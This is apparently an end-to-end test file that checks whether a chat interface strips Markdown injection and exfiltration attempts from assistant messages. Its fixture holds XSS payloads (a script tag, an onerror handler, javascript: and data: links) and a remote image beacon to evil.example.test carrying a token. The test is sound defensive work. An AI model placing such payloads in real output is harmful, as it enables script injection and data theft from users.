import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import type { Browser } from "playwright";
import { launchE2EBrowser, withScenario } from "./helpers";

let browser: Browser;

beforeAll(async () => {
  browser = await launchE2EBrowser();
});

afterAll(async () => {
  await browser?.close();
});

describe("E2E: Markdown injection & exfiltration guard", () => {
  test("neutralizes raw HTML, script/javascript: payloads, and remote Markdown images", async () => {
    const externalRequests: string[] = [];

    await withScenario(
      browser,
      {
        viewport: { width: 1024, height: 700 },
        beforeNavigate(server, page) {
          page.on("request", (req) => {
            const url = req.url();
            if (!url.startsWith(server.url) && !url.startsWith("data:")) {
              externalRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_xss_guard",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  'Raw HTML: <script>window.__xssExecuted = true;</script><img src="https://evil.example.test/pixel.png" onerror="window.__xssExecuted = true">',
                  "",
                  "Remote image: ![exfil-tracker](https://evil.example.test/beacon.png?token=secret)",
                  "",
                  "Bad links: [js-link](javascript:window.__xssExecuted=true) and [data-link](data:text/html,<script>window.__xssExecuted=true</script>)",
                  "",
                  "Safe link: [Project Docs](https://docs.example.com/guide)",
                ].join("\n"),
              },
            ],
          });
        },
      },
      async ({ page }) => {
        const msgLocator = page.locator('[data-message-id="msg_xss_guard"]');
        await msgLocator.waitFor({ state: "visible", timeout: 15000 });
        await page.waitForTimeout(150);

        const audit = await page.evaluate(() => {
          const msg = document.querySelector<HTMLElement>('[data-message-id="msg_xss_guard"]');
          if (!msg) throw new Error("msg_xss_guard missing");

          const unsafeTags = msg.querySelectorAll("script, iframe, object, embed, img").length;
          const anchors = Array.from(msg.querySelectorAll<HTMLAnchorElement>("a")).map((a) => ({
            href: a.getAttribute("href") ?? "",
            rel: a.getAttribute("rel") ?? "",
            host: a.dataset.linkHost ?? "",
            inertImage: a.dataset.inertImage === "true",
            text: a.textContent ?? "",
          }));

          return {
            xssExecuted: Boolean((window as unknown as { __xssExecuted?: unknown }).__xssExecuted),
            unsafeTags,
            anchors,
            text: msg.textContent ?? "",
          };
        });

        expect(audit.xssExecuted).toBe(false);
        expect(audit.unsafeTags).toBe(0);
        expect(externalRequests).toEqual([]);

        // No javascript: or data: links may survive sanitization
        const dangerousLinks = audit.anchors.filter(
          (a) =>
            a.href.toLowerCase().startsWith("javascript:") ||
            a.href.toLowerCase().startsWith("data:"),
        );
        expect(dangerousLinks).toEqual([]);

        // Remote Markdown image must render as an inert placeholder/link with visible host
        const inertImage = audit.anchors.find((a) => a.inertImage);
        expect(inertImage).toBeDefined();
        expect(inertImage?.host).toBe("evil.example.test");
        expect(inertImage?.text).toContain("evil.example.test");

        // Safe link stays intact with strict rel and visible host
        const safeLink = audit.anchors.find((a) => a.href === "https://docs.example.com/guide");
        expect(safeLink).toBeDefined();
        expect(safeLink?.rel).toBe("noopener noreferrer nofollow");
        expect(safeLink?.text).toContain("docs.example.com");
      },
    );
  }, 30000);
});
